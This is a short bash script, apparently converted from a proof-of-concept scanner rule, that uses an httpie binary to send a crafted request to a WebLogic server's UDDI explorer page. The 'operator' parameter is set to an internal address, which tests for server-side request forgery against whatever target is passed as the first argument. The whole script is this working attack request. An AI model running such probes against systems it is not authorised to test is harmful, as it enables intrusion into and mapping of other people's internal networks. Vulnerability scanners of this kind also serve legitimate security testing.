#!/bin/bash
# Converted from pocs\weblogic-ssrf.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/uddiexplorer/SearchPublicRegistries.jsp?rdoSearch=name&txtSearchname=sdf&txtSearchkey=&txtSearchfor=&selfor=Business+location&btnSubmit=Search&operator=http://127.1.1.1:700" "Cookie:publicinquiryurls=http://www-3.ibm.com/services/uddi/inquiryapi!IBM|http://www-3.ibm.com/services/uddi/v2beta/inquiryapi!IBM V2|http://uddi.rte.microsoft.com/inquire!Microsoft|http://services.xmethods.net/glue/inquire/uddi!XMethods|;"
